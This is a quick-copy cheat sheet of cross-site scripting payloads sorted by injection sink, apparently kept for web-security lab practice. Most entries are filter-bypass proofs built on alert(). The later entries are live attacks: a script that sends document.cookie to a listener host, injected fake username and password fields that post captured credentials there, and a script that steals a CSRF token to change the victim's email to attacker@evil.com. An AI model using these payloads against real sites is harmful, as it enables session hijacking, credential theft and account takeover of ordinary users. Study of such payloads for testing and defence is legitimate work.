# Quick-copy XSS Payload Snippets

Organized by sink type — see [`notes/xss-sink-reference.md`](../notes/xss-sink-reference.md) for how to identify which sink you're looking at.

```
# HTML body, unescaped
<script>alert(1)</script>

# Event-handler tag (innerHTML, or any context where <script> won't execute)
<img src=x onerror=alert(1)>
<svg onload=alert(1)>

# Attribute breakout (match the quote the template actually uses!)
" onmouseover="alert(1)
' onmouseover='alert(1)

# javascript: URI (href/src sinks, needs a click)
javascript:alert(document.cookie)

# JS string literal breakout
';alert(document.cookie)//

# JS string, backslash-cancelling trick (only when filter escapes quote but not backslash)
\'-alert(1)//

# Script tag close/reopen (when angle brackets pass but quotes/backslashes are filtered)
</script><script>alert(1)</script>

# JS template literal substitution (no breakout needed)
${alert(1)}

# AngularJS {{ }} sandbox bypass
{{constructor.constructor('alert(1)')()}}

# <select>/<option> sink
</option></select><img src=x onerror=alert(1)>

# JSON-in-script sink
\"-alert(1)}//

# Custom tag + autofocus trigger (all standard tags blocked)
<xss id=x onfocus=alert(document.cookie) tabindex=1>

# Forced-resize trigger (delivered via exploit server iframe)
<iframe src="https://TARGET/?param=%3Cbody%20onresize%3Dprint()%3E" onload="this.style.width='100px'"></iframe>

# SVG <animate> — sets a blocked attribute (e.g. href) dynamically at runtime
<svg><a><animate attributeName="href" values="javascript:alert(1)" /><text x="20" y="20">Click me</text></a></svg>

# No parentheses allowed — tagged template literal call
alert`1`

# Cookie exfiltration to a listener (Collaborator, webhook.site, etc.)
<script>fetch('https://YOUR-LISTENER', {method:'POST', mode:'no-cors', body: document.cookie})</script>

# Credential-capture via fake injected login fields
<input name=username id=username>
<input type=password name=password onclick="if(this.value.length) fetch('https://YOUR-LISTENER',{method:'POST',mode:'no-cors',body:username.value+':'+this.value})">

# Steal a live CSRF token and use it (defeats CSRF via XSS)
<script>
var req = new XMLHttpRequest();
req.open('GET', '/my-account', true);
req.onload = function() {
  var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
  var changeReq = new XMLHttpRequest();
  changeReq.open('POST', '/my-account/change-email', true);
  changeReq.send('csrf=' + token + '&email=attacker@evil.com');
};
req.send();
</script>
```
